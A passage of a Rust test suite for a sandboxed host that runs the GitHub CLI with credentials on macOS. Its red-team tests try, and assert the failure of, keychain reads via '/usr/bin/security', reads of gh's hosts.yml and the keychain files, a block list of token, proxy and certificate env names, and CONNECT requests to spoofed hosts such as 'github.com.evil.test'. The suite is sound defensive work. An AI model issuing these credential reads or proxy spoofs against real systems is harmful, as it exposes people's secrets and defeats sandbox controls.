    assert_eq!(refused, "CredentialRefused", "github is gh's alone");
    // a gh the repository put inside a root, found first on PATH: its token fetch would run it unconfined
    std::fs::copy(bin.join("gh"), r.join("gh")).unwrap();
    configure_with(&mut h, &r, &r, true);
    assert_eq!(code(&mut h, json!(["gh"]), json!({ "provider": "github", "manifest": hash })), "CredentialRefused");
    std::fs::remove_file(r.join("gh")).unwrap();
    configure_with(&mut h, &r, &bin, false);
    let unsandboxed = code(&mut h, json!(["gh"]), json!({ "provider": "github", "manifest": hash }));
    assert_eq!(unsandboxed, "SandboxFailed", "never the plain host with the person's token");
    h.close();
}

// --- red team: what a credentialed call can still reach (session window-ml-redteam-e3, rule 10) ---
//
// The rows above pin what the host GRANTS a credentialed call. These pin the edges it does not: the person's keychain
// behind `/usr/bin/security`, the credential stores on disk, the environment names that would point gh at another
// token, config, proxy or trust store, the person's home as a write target, how wide the network really is, and what
// git inherits from gh. Each row is measured against the real Seatbelt profile and fails if its guard is removed: the
// keychain row prints the item's secret when the exec set widens, the read row prints the marker when a deny goes, the
// env row starts the program, the home row finds a file, the network rows below lose their bound when the profile or
// the proxy's filter widens, the git row loses its binary.

/// A throwaway login-keychain item, created through `/usr/bin/security` outside the sandbox and deleted when it goes
/// out of scope: the probe for "nothing the `security` binary's ACL trusts is reachable from a credentialed call".
struct KeychainItem(String);

impl KeychainItem {
    /// An item under a name no other test or person uses; `None` when this machine refuses to create one (no
    /// `/usr/bin/security`, a locked keychain), so the row says it was not measured rather than pretending.
    fn create(service: &str, secret: &str) -> Option<KeychainItem> {
        let ok = Command::new("/usr/bin/security")
            .args(["add-generic-password", "-a", "window-ml-host-test", "-s", service, "-w", secret, "-U"])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        ok.then(|| KeychainItem(service.to_string()))
    }

    /// What the item holds, read outside the sandbox by the test itself.
    fn read(&self) -> Option<String> {
        let o = Command::new("/usr/bin/security").args(["find-generic-password", "-s", &self.0, "-w"]).output().ok()?;
        o.status.success().then(|| text(&o.stdout).trim().to_string())
    }
}

impl Drop for KeychainItem {
    fn drop(&mut self) {
        let _ = Command::new("/usr/bin/security")
            .args(["delete-generic-password", "-s", &self.0])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
    }
}

/// A file the test wrote outside the sandbox, removed when the row ends whatever it asserted.
struct ProbeFile(PathBuf);

impl ProbeFile {
    /// A file at `path` holding `body`; `None` when it cannot be written, so the row reports that instead of passing.
    fn create(path: PathBuf, body: &str) -> Option<ProbeFile> {
        if let Some(dir) = path.parent() {
            std::fs::create_dir_all(dir).ok()?;
        }
        std::fs::write(&path, body).ok()?;
        Some(ProbeFile(path))
    }
}

impl Drop for ProbeFile {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.0);
    }
}

#[test]
fn a_credentialed_call_cannot_exec_security_and_read_a_keychain_item() {
    // gh reaches the person's keychain by exec'ing /usr/bin/security, whose ACL trusts that binary for every item any
    // CLI stored through it. The credentialed profile's exec set is program-only ({gh, git's helpers}), so the binary
    // is not there at all; the read deny behind it is the second guard, pinned by the row below.
    if !cfg!(target_os = "macos") {
        return;
    }
    let secret = "wml_keychain_probe_value";
    let Some(item) = KeychainItem::create(&format!("window-ml-host-test-{}", std::process::id()), secret) else {
        eprintln!("this machine would not create a throwaway keychain item; the keychain is not checked");
        return;
    };
    assert_eq!(
        item.read().as_deref(),
        Some(secret),
        "the probe item is not readable outside the sandbox: the row proves nothing"
    );
    let (_d, r) = root();
    // The call's own process, then a nested shell: both are inside the profile's exec rule, so neither is an argv[0]
    // check that a subprocess could step around.
    let body = format!(
        "(security find-generic-password -s {svc} -w 2>&1); echo \"rc1=$?\"\n\
         (exec 2>&1; /bin/bash -c 'security find-generic-password -s {svc} -w'); echo \"rc2=$?\"",
        svc = item.0
    );
    let (_b, bin) = fake_program("gh", &body);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (f, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": { "provider": "github", "manifest": gh_manifest_hash() } }));
    assert_eq!(f["credential"]["profile"], json!("credentialed:github"));
    let out = text(&h.read_all(&d["stdout"]));
    let err = text(&h.read_all(&d["stderr"]));
    assert!(!out.contains(secret) && !err.contains(secret), "a credentialed call read the keychain item: {out}{err}");
    assert!(out.contains("rc1=") && !out.contains("rc1=0"), "security did not fail under the profile: {out}");
    assert!(!out.contains("rc2=0"), "a nested shell reached security: {out}");
    let both = format!("{out}{err}").to_lowercase();
    assert!(
        both.contains("permitted") || both.contains("denied"),
        "the denial does not name a permission error: out=[{out}] err=[{err}]"
    );
    h.close();
}

#[test]
fn a_credentialed_call_cannot_read_the_gh_config_or_the_keychain_directory() {
    // The credential stores on disk, with a HOME the test owns: gh's config and the keychains directory. The
    // unsandboxed control runs the same commands through the same host, so a missing file cannot pass the row.
    if !cfg!(target_os = "macos") {
        return;
    }
    let home = tempfile::tempdir().unwrap();
    let marker = "wml_credential_store_marker";
    let Some(gh_cfg) = ProbeFile::create(home.path().join(".config/gh/hosts.yml"), marker) else { return };
    let Some(kc) = ProbeFile::create(home.path().join("Library/Keychains/login.keychain-db"), marker) else { return };
    let (_d, r) = root();
    // Bash's own opens, not a helper program: the credentialed profile's exec set is program-only, so `cat` or `ls`
    // would fail on the exec rule and the row would never reach the read rule it is here to measure.
    let body = "( { IFS= read -r l < \"$HOME/.config/gh/hosts.yml\"; } 2>&1; echo \"rc1=$?\"; echo \"got=[$l]\" )\n\
                ( { IFS= read -r k < \"$HOME/Library/Keychains/login.keychain-db\"; } 2>&1; echo \"rc2=$?\"; echo \"gotk=[$k]\" )\n\
                files=(\"$HOME/Library/Keychains/\"*); echo \"n=${#files[@]} first=${files[0]##*/}\"";
    let (_b, bin) = fake_program("gh", body);
    let mut h = Host::start_with_env(&[("HOME", home.path().to_str().unwrap())]);
    if !h.sandbox_available() {
        return h.close();
    }
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    // Control: unsandboxed and without the credential (a credentialed call never runs unsandboxed), both reads see what
    // the test wrote.
    configure_with(&mut h, &r, &bin, false);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r }));
    let ctl = format!("{}{}", text(&h.read_all(&d["stdout"])), text(&h.read_all(&d["stderr"])));
    assert!(ctl.contains(marker), "the control did not read the probe files: {ctl}");
    // Under the credentialed profile both are refused.
    configure_with(&mut h, &r, &bin, true);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    let out = text(&h.read_all(&d["stdout"]));
    let err = text(&h.read_all(&d["stderr"]));
    assert!(!out.contains(marker) && !err.contains(marker), "a credentialed call read a credential store: {out}{err}");
    assert!(!out.contains("rc1=0"), "gh's config was readable under the credentialed profile: {out}");
    assert!(!out.contains("rc2=0"), "a keychain file was readable under the credentialed profile: {out}");
    // A glob that cannot read the directory leaves its pattern unexpanded: the listing itself is denied too, not only
    // the file the row wrote.
    assert!(out.contains("first=*"), "the keychains directory was listed under the credentialed profile: {out}");
    drop((gh_cfg, kc));
    h.close();
}

#[test]
fn a_credentialed_call_cannot_set_any_environment_name_that_would_point_gh_elsewhere() {
    // Every name that moves gh's token, host, config, proxy or trust store. Enumerated, in the case a call would write
    // it, and by prefix as well as by name: a refusal is `EnvRefused` and the program never starts.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", "true");
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    let names = [
        "GH_TOKEN",
        "gh_token",
        "Gh_Token",
        "GH_HOST",
        "GH_REPO",
        "gh_repo",
        "GH_CONFIG_DIR",
        "gh_config_dir",
        "GH_ENTERPRISE_TOKEN",
        "GITHUB_TOKEN",
        "github_token",
        "GH_ANYTHING_AT_ALL",
        "GITHUB_WHATEVER",
        "HTTPS_PROXY",
        "https_proxy",
        "Http_Proxy",
        "ALL_PROXY",
        "all_proxy",
        "NO_PROXY",
        "no_proxy",
        "SSL_CERT_FILE",
        "ssl_cert_file",
        "SSL_CERT_DIR",
        "SSL_CERT_PATH",
    ];
    for name in names {
        let e = h
            .call(
                "spawn",
                json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred.clone(), "env": { name: "x" } }),
            )
            .unwrap_err();
        assert_eq!(e.0, "EnvRefused", "{name}: {e:?}");
        assert!(e.1.contains(name), "{name}: the refusal does not name it: {e:?}");
    }
    // The control: a name on the free list is accepted, so the refusals above are not a blanket no-env rule.
    h.ok("spawn", json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred, "env": { "LC_ALL": "C" } }));
    h.close();
}

#[test]
fn a_repository_or_host_named_in_the_hosts_own_environment_never_reaches_a_credentialed_call() {
    // The call's own `env` is the row above; this is the environment the host itself was started with.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", "echo \"repo=[$GH_REPO] host=[$GH_HOST] lang=[$LC_ALL]\"");
    let mut h = Host::start_with_env(&[("GH_REPO", "p/q"), ("GH_HOST", "ghe.example.com"), ("LC_ALL", "C")]);
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    // `LC_ALL` is the control: a variable the base passes does arrive.
    assert_eq!(text(&h.read_all(&d["stdout"])).trim(), "repo=[] host=[] lang=[C]");
    h.close();
}

/// The folder of the git program itself, for a call's `path`. `/usr/bin/git` on macOS is a launcher that first looks
/// for the selected developer tools.
fn real_git_dir() -> PathBuf {
    let out = std::process::Command::new("git").arg("--exec-path").output().expect("git runs");
    let git = Path::new(String::from_utf8_lossy(&out.stdout).trim()).join("git");
    git.canonicalize().expect("git is in its own exec path").parent().unwrap().to_path_buf()
}

#[test]
fn a_git_under_a_credentialed_call_reads_the_repositorys_config_and_no_other() {
    // Both of the person's global files rewrite the remote's URL and name another repository for gh. The same git reads
    // them once the host's two names are unset, under the same profile, so they are there and readable.
    let home = tempfile::tempdir().unwrap();
    let home = home.path().canonicalize().unwrap();
    let (_d, r) = root();
    let repo = r.join("proj");
    std::fs::create_dir_all(repo.join(".git/objects")).unwrap();
    std::fs::create_dir_all(repo.join(".git/refs")).unwrap();
    std::fs::write(repo.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
    std::fs::write(
        repo.join(".git/config"),
        "[core]\n\trepositoryformatversion = 0\n[remote \"origin\"]\n\turl = https://github.com/me/proj\n",
    )
    .unwrap();
    let body = "ask() {\n\
                echo \"$1 url=[$(git remote get-url origin)]\"\n\
                echo \"$1 resolved=[$(git config --get remote.origin.gh-resolved)]\"\n\
                echo \"$1 identity=[$(git config --get user.name)]\"\n\
                }\n\
                echo \"global=[$GIT_CONFIG_GLOBAL] nosystem=[$GIT_CONFIG_NOSYSTEM]\"\n\
                ask held\n\
                git config --show-origin --list | while read -r l; do echo \"from $l\"; done\n\
                unset GIT_CONFIG_GLOBAL GIT_CONFIG_NOSYSTEM\n\
                ask unset";
    let (_b, bin) = fake_program("gh", body);
    let git_dir = real_git_dir();
    for file in [".gitconfig", ".config/git/config"] {
        let planted = home.join(file);
        std::fs::create_dir_all(planted.parent().unwrap()).unwrap();
        std::fs::write(
            &planted,
            "[url \"https://github.com/other/\"]\n\tinsteadOf = https://github.com/me/\n\
             [remote \"origin\"]\n\tgh-resolved = p/q\n[user]\n\tname = Person\n",
        )
        .unwrap();
        let mut h = Host::start_with_env(&[("HOME", home.to_str().unwrap())]);
        if !holds_credentials(&mut h) {
            return h.close();
        }
        h.ok("configure", json!({ "roots": [r], "sandbox": true, "path": [bin, git_dir, "/usr/bin", "/bin"] }));
        let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
        let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": repo, "credential": cred }));
        assert_eq!(d["envelope"]["profile"], json!("credentialed:github"), "{d}");
        let out = text(&h.read_all(&d["stdout"]));
        let all = format!("{file}: {out}{}", text(&h.read_all(&d["stderr"])));
        for line in [
            "global=[/dev/null] nosystem=[1]",
            "held url=[https://github.com/me/proj]",
            "held resolved=[]",
            "held identity=[]",
            "unset url=[https://github.com/other/proj]",
            "unset resolved=[p/q]",
            "unset identity=[Person]",
        ] {
            assert!(out.lines().any(|l| l == line), "no line {line:?} in {all}");
        }
        // Every value came from the repository's file or from the host's own settings, and some came from each.
        let from: Vec<&str> = out.lines().filter_map(|l| l.strip_prefix("from ")).collect();
        assert!(from.iter().any(|l| l.starts_with("file:.git/config")), "{all}");
        assert!(from.iter().any(|l| l.starts_with("command line:")), "{all}");
        assert!(from.iter().all(|l| l.starts_with("file:.git/config") || l.starts_with("command line:")), "{all}");
        std::fs::remove_file(&planted).unwrap();
        h.close();
    }
}

#[test]
fn a_credentialed_call_cannot_write_under_the_persons_home() {
    // The call's HOME is the person's own. Its writable paths are the roots and its temp dir, so every attempt here must
    // fail and leave the directory as it was: a new file, a new directory, and an append to a file that exists.
    if !cfg!(target_os = "macos") {
        return;
    }
    let home = tempfile::tempdir().unwrap();
    let target = home.path().join("existing.txt");
    std::fs::write(&target, "untouched").unwrap();
    let (_d, r) = root();
    let body = "(echo x > \"$HOME/created.txt\") 2>&1; echo \"rc1=$?\"\n\
                (mkdir \"$HOME/created-dir\") 2>&1; echo \"rc2=$?\"\n\
                (echo appended >> \"$HOME/existing.txt\") 2>&1; echo \"rc3=$?\"";
    let (_b, bin) = fake_program("gh", body);
    let mut h = Host::start_with_env(&[("HOME", home.path().to_str().unwrap())]);
    if !h.sandbox_available() {
        return h.close();
    }
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    // Control: unsandboxed and without the credential, the same three writes land (so the row measures the profile, not
    // a read-only filesystem).
    configure_with(&mut h, &r, &bin, false);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r }));
    assert!(text(&h.read_all(&d["stdout"])).contains("rc3=0"), "the control's writes did not run");
    assert!(home.path().join("created.txt").exists());
    std::fs::remove_file(home.path().join("created.txt")).unwrap();
    std::fs::remove_dir(home.path().join("created-dir")).unwrap();
    std::fs::write(&target, "untouched").unwrap();
    // Under the credentialed profile nothing lands.
    configure_with(&mut h, &r, &bin, true);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    let out = text(&h.read_all(&d["stdout"]));
    assert!(
        !out.contains("rc1=0") && !out.contains("rc2=0") && !out.contains("rc3=0"),
        "a write under HOME succeeded: {out}"
    );
    assert!(!home.path().join("created.txt").exists(), "a file appeared under the person's home");
    assert!(!home.path().join("created-dir").exists(), "a directory appeared under the person's home");
    assert_eq!(std::fs::read_to_string(&target).unwrap(), "untouched", "an existing file under HOME was appended to");
    h.close();
}

// The v1 FINDING row (`the_credentialed_profiles_network_reaches_any_443_host_not_only_githubs`) is gone: it recorded
// that the profile allowed `(remote tcp "*:443")`, so a credentialed call reached any HTTPS host directly. PR 2a's
// profile allows one address, the call's own proxy port. Its flip, measured through a real call, is
// `a_credentialed_call_reaches_the_network_only_through_its_proxy` in the proxy section below.

#[test]
fn git_under_a_credentialed_gh_runs_and_yields_no_credential() {
    // gh's exec set carries git's helpers, and Seatbelt is inherited, so a git gh starts runs under the same profile.
    // What such a git can do is the finding: it runs, the credential helper git is configured with cannot produce
    // anything (its binary is outside the exec set and its store is read-denied), and git cannot reach a port the
    // profile does not hold.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let body = format!(
        "(git --version) 2>&1; echo \"rc1=$?\"\n\
         echo \"helper=[$(git config --get credential.helper 2>&1)]\"\n\
         (printf 'protocol=https\\nhost=github.com\\n\\n' | git credential fill) 2>&1; echo \"rc3=$?\"\n\
         (git ls-remote https://127.0.0.1:{port}/x) 2>&1 | tail -2; echo \"rc2=$?\""
    );
    let (_b, bin) = fake_program("gh", &body);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    configure_with(&mut h, &r, &bin, true);
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    assert_eq!(d["envelope"]["profile"], json!("credentialed:github"), "{d}");
    let out = text(&h.read_all(&d["stdout"]));
    let err = text(&h.read_all(&d["stderr"]));
    let both = format!("{out}{err}");
    assert!(
        out.contains("rc1=0"),
        "git is not runnable under the credentialed profile (its exec set is gh's alone): {both}"
    );
    assert!(out.contains("git version"), "git --version printed nothing: {both}");
    // A helper may well be configured (Apple Git names `osxkeychain`); what matters is that it returns no credential.
    for line in both.lines().filter(|l| l.starts_with("password=")) {
        assert_eq!(line.trim(), "password=", "git credential fill returned a credential: {both}");
    }
    assert!(!out.contains("rc2=0"), "git reached a port the profile does not hold: {both}");
    assert!(
        both.to_lowercase().contains("permitted") || both.to_lowercase().contains("denied"),
        "the refusal is not the profile's: {both}"
    );
    h.close();
}

/// What a credentialed call's git is on macOS. The call finds it first on its PATH in a directory of the host, which
/// holds `git` and nothing else, and it starts its https helper; the launcher at `/usr/bin/git` does not start.
#[cfg(target_os = "macos")]
#[test]
fn a_credentialed_call_finds_the_git_behind_the_launcher_first_and_the_launcher_does_not_start() {
    let (_d, r) = root();
    let folder = std::process::Command::new("/usr/bin/xcode-select").arg("-p").output().unwrap();
    let real = Path::new(text(&folder.stdout).trim()).join("usr/bin/git").canonicalize().unwrap();
    std::fs::create_dir(r.join("bare")).unwrap();
    std::os::unix::fs::symlink(&real, r.join("bare/git")).unwrap();
    // Nothing listens on port 9: the helper says so once it has started, and git says so when it finds no helper.
    let body = "echo \"found=$(command -v git)\"\n\
                echo \"path=$PATH\"\n\
                echo \"names=$(cd \"${PATH%%:*}\" && echo *)\"\n\
                git --version; echo \"git=$?\"\n\
                echo \"helper=$(git ls-remote https://127.0.0.1:9/x 2>&1)\"\n\
                echo \"bare-exec=$(./bare/git --exec-path)\"\n\
                echo \"bare-helper=$(./bare/git ls-remote https://127.0.0.1:9/x 2>&1)\"\n\
                echo \"said=$( (/usr/bin/git --version) 2>&1)\"\n\
                (/usr/bin/git --version) 2>/dev/null; echo \"launcher=$?\"";
    let (_b, bin) = fake_program("gh", body);
    let mut h = Host::start();
    if !holds_credentials(&mut h) {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
    let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
    let all = format!("{}{}", text(&h.read_all(&d["stdout"])), text(&h.read_all(&d["stderr"])));
    let of = |k: &str| all.lines().find_map(|l| l.strip_prefix(k)).unwrap_or_else(|| panic!("no {k} in {all}"));
    let (first, rest) = of("path=").split_once(':').unwrap();
    assert_eq!(rest, format!("{}:/usr/bin:/bin", bin.display()), "the session's own PATH follows: {all}");
    assert_eq!(of("found="), format!("{first}/git"), "{all}");
    assert_eq!(of("names="), "git", "{all}");
    assert_eq!(of("git="), "0", "{all}");
    assert!(of("helper=").contains("unable to access 'https://127.0.0.1:9/x/'"), "{all}");
    // Control: by a link with no `libexec` beside its `bin`, git looks in a folder built into it, which is another one.
    let built_in = Path::new(of("bare-exec="));
    assert!(!built_in.starts_with(r.join("bare")), "{all}");
    if !built_in.exists() {
        assert!(of("bare-helper=").contains("'remote-https' is not a git command"), "{all}");
    } else {
        eprintln!("not checked: that the bare link finds no https helper, since {} exists", built_in.display());
    }
    assert_ne!(of("launcher="), "0", "{all}");
    assert!(of("said=").contains("Operation not permitted"), "{all}");
    h.close();
}

/// guards: the call is refused git, and not started with the launcher, where the host has no place for the link.
#[cfg(target_os = "macos")]
#[test]
fn a_credentialed_call_of_a_host_with_no_usable_state_directory_runs_and_may_exec_no_git() {
    use std::os::unix::fs::PermissionsExt as _;
    let (_d, r) = root();
    let plain = tempfile::tempdir().unwrap();
    // A directory on a PATH cannot hold a `:`.
    let colon = tempfile::Builder::new().prefix("a:b").tempdir().unwrap();
    let folder = std::process::Command::new("/usr/bin/xcode-select").arg("-p").output().unwrap();
    let real = Path::new(text(&folder.stdout).trim()).join("usr/bin/git").canonicalize().unwrap();
    let real = real.display();
    let body =
        format!("echo started\n(git --version) 2>&1; echo \"git=$?\"\n('{real}' --version) 2>&1; echo \"by path=$?\"");
    let (_b, bin) = fake_program("gh", &body);
    for (state, mode, runs) in [(&plain, 0o700, true), (&plain, 0o755, false), (&colon, 0o700, false)] {
        std::fs::set_permissions(state.path(), std::fs::Permissions::from_mode(mode)).unwrap();
        let mut h = Host::start_with_env(&[("WMLHOST_STATE_DIR", state.path().to_str().unwrap())]);
        if !holds_credentials(&mut h) {
            return h.close();
        }
        configure_with(&mut h, &r, &bin, true);
        let cred = json!({ "provider": "github", "manifest": gh_manifest_hash() });
        let (_, d) = h.run(json!({ "argv": ["gh", "api", "/x"], "cwd": r, "credential": cred }));
        let out = text(&h.read_all(&d["stdout"]));
        assert!(out.starts_with("started\n"), "{mode:o}: {out}");
        assert_eq!(out.contains("git=0"), runs, "{mode:o}: {out}");
        assert_eq!(out.contains("by path=0"), runs, "{mode:o}: {out}");
        assert_eq!(out.contains("Operation not permitted"), !runs, "{mode:o}: {out}");
        h.close();
    }
}

// --- red team: the credentialed call's network, through the proxy the host runs for it (PR 2a, rows 1 to 10) ---
//
// The bound is one outbound address, the call's own `127.0.0.1:<P>`, and behind it a proxy that admits only
// `CONNECT <listed host>:443`. src/proxy.rs has unit rows for the request line; every row here goes through a REAL
// call instead: the proxy is a port on this machine, so a test talks to it the way any local process could while the
// call runs, and the call's own reach is measured from inside its profile. The proxy runs in the host process,
// OUTSIDE Seatbelt, so its filter is all that stands between a call and any address the host can reach.

/// The fake gh these rows run, in the roles they need. `gh api /hold` prints the call's proxy and waits for `release`
/// in the root (a `read -t` away: the credentialed profile's exec set carries no `sleep`); `gh api /short` prints it
/// and ends; anything else probes its own proxy port and the one named in `other-port`.
fn proxy_body(r: &Path) -> String {
    let rel = r.join("release");
    format!(
        "P=${{HTTPS_PROXY##*:}}\n\
         case \"$2\" in\n\
         /short) echo \"proxy=$HTTPS_PROXY\"; exit 0 ;;\n\
         /hold) echo \"proxy=$HTTPS_PROXY\"; while [ ! -f \"{rel}\" ]; do read -t 1 < /dev/zero; done; exit 0 ;;\n\
         esac\n\
         other=\"\"\n\
         read -r other < \"{r}/other-port\" 2>/dev/null\n\
         echo \"other=$other\"\n\
         (exec 3<>/dev/tcp/127.0.0.1/$other) 2>&1; echo \"other-rc=$?\"\n\
         (exec 4<>/dev/tcp/127.0.0.1/$P) 2>&1; echo \"own-rc=$?\"",
        rel = rel.display(),
        r = r.display()
    )
}

impl Host {
    /// A credentialed call started and held open, with its proxy's port: the port answers while the call runs, so a
    /// row can probe it from outside the profile. Ends with [`Host::release_held`].
    fn hold_with_proxy(&mut self, r: &Path) -> (String, u16) {
        let _ = std::fs::remove_file(r.join("release"));
        let id = self.ok(
            "spawn",
            json!({ "argv": ["gh", "api", "/hold"], "cwd": r, "timeoutMs": 60_000,
                        "credential": { "provider": "github", "manifest": gh_manifest_hash() } }),
        )["id"]
            .as_str()
            .unwrap()
            .to_string();
        self.ok("start", json!({ "id": id }));
        let mut seen = String::new();
        for _ in 0..100 {
            let v = self.ok("peek", json!({ "id": id, "bytes": 4096 }));
            seen = text(&peek_bytes(&v["stdout"]));
            if seen.contains('\n') {
                break;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        let port = seen
            .split("proxy=http://127.0.0.1:")
            .nth(1)
            .and_then(|s| s.split(|c: char| !c.is_ascii_digit()).next())
            .and_then(|s| s.parse::<u16>().ok())
            .unwrap_or_else(|| panic!("the call printed no proxy port: {seen:?}"));
        (id, port)
    }

    /// Ends a held call: the file its body waits for, then its done.
    fn release_held(&mut self, r: &Path, id: &str) -> Value {
        std::fs::write(r.join("release"), b"go").unwrap();
        self.done(id)
    }
}

/// Asks the proxy on `port` one request head, from outside any call, and returns the bytes it answers; empty means it
/// closed without one. A reset counts as closed without one: dropping a client that has bytes still unread is what
/// the kernel does to a socket the host closes, and row 8 relies on it. One read: an admitted CONNECT answers its
/// status line and then holds the connection open for the TLS that would follow.
fn ask_proxy(port: u16, head: &[u8]) -> String {
    let mut c = std::net::TcpStream::connect(("127.0.0.1", port)).expect("the proxy takes a local connection");
    c.set_read_timeout(Some(Duration::from_secs(20))).unwrap();
    c.write_all(head).unwrap();
    let mut buf = [0u8; 1024];
    match c.read(&mut buf) {
        Ok(0) => String::new(),
        Ok(n) => text(&buf[..n]),
        Err(e) if e.kind() == std::io::ErrorKind::ConnectionReset => String::new(),
        Err(e) => panic!("the proxy answered nothing: {e}"),
    }
}

#[test]
fn an_unlisted_authority_gets_403_before_anything_is_dialled() {
    // Row 1. Refused BEFORE a dial: the proxy is the host's own process, so an outbound connection it made would be
    // bounded by nothing but its filter. An authority naming the test's listener is the witness — it must see none.
    if !cfg!(target_os = "macos") {
        return;
    }
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let witness = listener.local_addr().unwrap().port();
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", &proxy_body(&r));
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (id, p) = h.hold_with_proxy(&r);
    // The port answers at all, so the refusals below are the filter and not a dead listener.
    let control = ask_proxy(p, b"CONNECT github.com:443 HTTP/1.1\r\n\r\n");
    assert!(!control.starts_with("HTTP/1.1 403"), "the call's own proxy refused a listed host: {control}");
    for head in [
        format!("CONNECT 127.0.0.1:{witness} HTTP/1.1\r\n\r\n"),
        "CONNECT example.com:443 HTTP/1.1\r\n\r\n".to_string(),
        "CONNECT raw.githubusercontent.com.evil.test:443 HTTP/1.1\r\n\r\n".to_string(),
    ] {
        let a = ask_proxy(p, head.as_bytes());
        assert!(a.starts_with("HTTP/1.1 403"), "{head:?} was not refused: {a:?}");
    }
    std::thread::sleep(Duration::from_millis(300));
    assert!(listener.accept().is_err(), "the proxy dialled an authority it refused");
    h.release_held(&r, &id);
    h.close();
}

#[test]
fn a_listed_host_is_admitted_only_on_the_port_its_grant_names() {
    // Row 2. The grant names port 443 and nothing else, and the port is part of the authority: every other one is an
    // unlisted destination even when the name is GitHub's.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", &proxy_body(&r));
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (id, p) = h.hold_with_proxy(&r);
    for port in ["80", "22", "8443", "4430", "0443", "+443", ""] {
        let head = format!("CONNECT github.com:{port} HTTP/1.1\r\n\r\n");
        let a = ask_proxy(p, head.as_bytes());
        assert!(a.starts_with("HTTP/1.1 403"), "github.com:{port} was not refused: {a:?}");
    }
    h.release_held(&r, &id);
    h.close();
}

#[test]
fn every_authority_spoof_is_refused_through_a_real_call() {
    // Row 3, each spelled as a client could: a suffix, a fragment, userinfo, an IP literal in both families, an
    // escape, and a header that claims another name. `GITHUB.COM.:443` is ADMITTED (case and one root dot fold to
    // the listed name), so the row measures the normalisation and not only the refusals.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", &proxy_body(&r));
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    configure_with(&mut h, &r, &bin, true);
    let (id, p) = h.hold_with_proxy(&r);
    for head in [
        "CONNECT github.com.evil.test:443 HTTP/1.1\r\n\r\n",
        "CONNECT evil.test#@github.com:443 HTTP/1.1\r\n\r\n",
        "CONNECT github.com@evil.test:443 HTTP/1.1\r\n\r\n",
        "CONNECT user:pass@github.com:443 HTTP/1.1\r\n\r\n",
        "CONNECT 140.82.112.3:443 HTTP/1.1\r\n\r\n",
        "CONNECT [::1]:443 HTTP/1.1\r\n\r\n",
        "CONNECT %67ithub.com:443 HTTP/1.1\r\n\r\n",
        "CONNECT github.com.:443x HTTP/1.1\r\n\r\n",
        "CONNECT example.com:443 HTTP/1.1\r\nHost: github.com:443\r\n\r\n",
        "CONNECT example.com:443 HTTP/1.1\r\nHost: github.com\r\nHost: github.com\r\n\r\n",
    ] {
        let a = ask_proxy(p, head.as_bytes());
        assert!(a.starts_with("HTTP/1.1 403"), "{head:?} was not refused: {a:?}");
    }
    for head in [
        "CONNECT GITHUB.COM.:443 HTTP/1.1\r\n\r\n",
        // A header naming another host steers nothing either way: only the request line counts.
        "CONNECT github.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n",
    ] {
        let a = ask_proxy(p, head.as_bytes());
        assert!(!a.starts_with("HTTP/1.1 403"), "{head:?} is a listed authority and was refused: {a:?}");
    }
    h.release_held(&r, &id);
    h.close();
}

#[test]
fn only_a_connect_request_line_is_served() {
    // Row 4. The proxy is a tunnel for CONNECT alone: an absolute-URI request asks it to proxy plain HTTP by itself,
    // and a bare origin-form request is not addressed to it at all.
    if !cfg!(target_os = "macos") {
        return;
    }
    let (_d, r) = root();
    let (_b, bin) = fake_program("gh", &proxy_body(&r));
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
